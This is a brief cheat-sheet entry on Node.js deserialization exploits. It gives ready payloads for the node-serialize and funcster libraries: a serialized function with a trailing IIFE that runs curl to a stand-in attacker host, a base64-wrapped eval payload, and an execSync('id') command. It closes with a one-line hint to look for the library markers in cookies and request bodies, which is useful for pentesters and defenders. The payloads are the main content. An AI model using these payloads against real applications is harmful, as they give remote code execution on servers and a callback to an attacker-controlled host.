# Node.js Deserialization

### node-serialize IIFE Pattern

The `node-serialize` library uses `_$$ND_FUNC$$_` to mark serialized functions.
Appending `()` creates an IIFE that executes during deserialization.

```javascript
// Trailing () causes immediate execution
{"role":"_$$ND_FUNC$$_function(){require('child_process').execSync('curl http://attacker.com/cb')}()"}

// Base64-wrapped to avoid character issues
{"p":"_$$ND_FUNC$$_function(){eval(Buffer.from('BASE64PAYLOAD','base64').toString())}()"}
```

### funcster

```javascript
// funcster deserializes via new Function() constructor
{"__js_function": "function(){return require('child_process').execSync('id').toString()}"}
```

Look for `_$$ND_FUNC$$_` and `__js_function` in cookies, session tokens, and request
bodies.

---
